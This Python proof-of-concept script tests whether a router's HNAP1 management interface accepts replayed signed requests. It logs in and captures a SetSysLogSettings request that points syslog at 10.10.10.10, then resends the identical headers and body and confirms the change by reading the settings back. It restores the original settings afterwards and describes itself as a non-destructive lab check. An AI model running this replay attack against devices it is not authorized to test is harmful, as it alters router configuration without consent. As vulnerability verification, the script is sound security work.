#!/usr/bin/env python3
"""Fast, non-destructive HNAP1 same-session capture-replay verification."""

import sys

import hnap_common as hnap

TEST_SETTINGS = {"SysLog": "true", "IPAddress": "10.10.10.10"}


def main():
    if not hnap.HOST or hnap.PASSWORD is None:
        print("Usage: HNAP_HOST=<device-ip> HNAP_PWD=<admin-password> python3 poc.py")
        print("Use an explicitly empty HNAP_PWD for an empty laboratory password.")
        return 2
    if hnap.URL.lower().startswith("http://localhost") or hnap.HOST == "127.0.0.1":
        print("[INCONCLUSIVE] Set HNAP_HOST to the authorized device address.")
        return 2

    original = None
    private_key = None
    uid = None
    vulnerable = False
    outcome = 2
    baseline_confirmed = False
    try:
        private_key, uid = hnap.login()
        print("[+] Laboratory login succeeded; session secrets are not displayed.")

        response, result = hnap.send_action(
            private_key, uid, "GetSysLogSettings"
        )
        if response.status_code != 200 or result.upper() != "OK":
            raise hnap.HnapError(
                f"Initial read failed: HTTP {response.status_code}, Result={result}"
            )
        original = {
            "SysLog": hnap.xml_value(response.text, "SysLog"),
            "IPAddress": hnap.xml_value(response.text, "IPAddress"),
        }
        print(f"[+] Original settings read: {original}")

        # Build and send the request that represents the captured traffic.
        headers = hnap.action_headers(
            private_key, uid, "SetSysLogSettings"
        )
        body = hnap.soap_body("SetSysLogSettings", TEST_SETTINGS)
        response, result = hnap.send_action(
            private_key, uid, "SetSysLogSettings", TEST_SETTINGS
        )
        if response.status_code != 200 or result.upper() != "OK":
            raise hnap.HnapError(
                f"Baseline Set failed: HTTP {response.status_code}, Result={result}"
            )

        response, result = hnap.send_action(
            private_key, uid, "GetSysLogSettings"
        )
        first = {
            "SysLog": hnap.xml_value(response.text, "SysLog"),
            "IPAddress": hnap.xml_value(response.text, "IPAddress"),
        }
        if response.status_code != 200 or result.upper() != "OK" or first != TEST_SETTINGS:
            raise hnap.HnapError(
                f"Baseline Set was not confirmed by read-back: {first}"
            )
        print("[+] Captured request was accepted and confirmed once.")
        baseline_confirmed = True

        # Make the replay's effect observable before resending identical bytes.
        hnap.restore_syslog(private_key, uid, original)
        print("[+] Settings reset before replay.")

        print("[REPLAY] No new login, no re-authentication, no HMAC recalculation:")
        print("         resending the original HNAP_AUTH, ts, uid, SOAPAction, and body.")
        response, result = hnap.replay_action(headers, body)
        if response.status_code != 200 or result.upper() != "OK":
            raise hnap.HnapError(
                f"Replay rejected: HTTP {response.status_code}, Result={result}"
            )

        response, result = hnap.send_action(
            private_key, uid, "GetSysLogSettings"
        )
        replayed = {
            "SysLog": hnap.xml_value(response.text, "SysLog"),
            "IPAddress": hnap.xml_value(response.text, "IPAddress"),
        }
        vulnerable = (
            response.status_code == 200
            and result.upper() == "OK"
            and replayed == TEST_SETTINGS
        )
        if not vulnerable:
            raise hnap.HnapError(
                f"Replay returned OK but its effect was not confirmed: {replayed}"
            )

        print("[VULNERABLE] The identical HNAP_AUTH, timestamp, uid, SOAPAction,")
        print("             and SOAP body re-executed SetSysLogSettings.")
        print("             Read-back confirmed SysLog=true, IPAddress=10.10.10.10.")
        outcome = 0
    except (hnap.HnapError, ValueError) as error:
        if baseline_confirmed:
            print(f"[NOT VULNERABLE] Replay was not confirmed: {error}")
            print("                 This is a single-version test result, not a")
            print("                 guarantee that other firmware or actions are safe.")
            outcome = 1
        else:
            print(f"[INCONCLUSIVE] Test setup failed: {error}")
            print("               The baseline could not be established; no replay")
            print("               conclusion is possible from this run.")
            outcome = 2
    except KeyboardInterrupt:
        print("\n[INCONCLUSIVE] Interrupted by user.")
        outcome = 130
    finally:
        if baseline_confirmed and original is not None and private_key is not None and uid is not None:
            try:
                hnap.restore_syslog(private_key, uid, original)
                print("[+] Original syslog settings restored and verified.")
            except (hnap.HnapError, ValueError) as error:
                print(f"[RESTORE FAILED] {error}")
                print(f"[MANUAL RESTORE REQUIRED] Original settings: {original}")
                if vulnerable:
                    print("[RESTORE INCOMPLETE] Vulnerability was confirmed, but cleanup failed.")
                outcome = 1
        print("[+] No reboot, long-window probe, or persistent payload was used.")

    return outcome


if __name__ == "__main__":
    sys.exit(main())
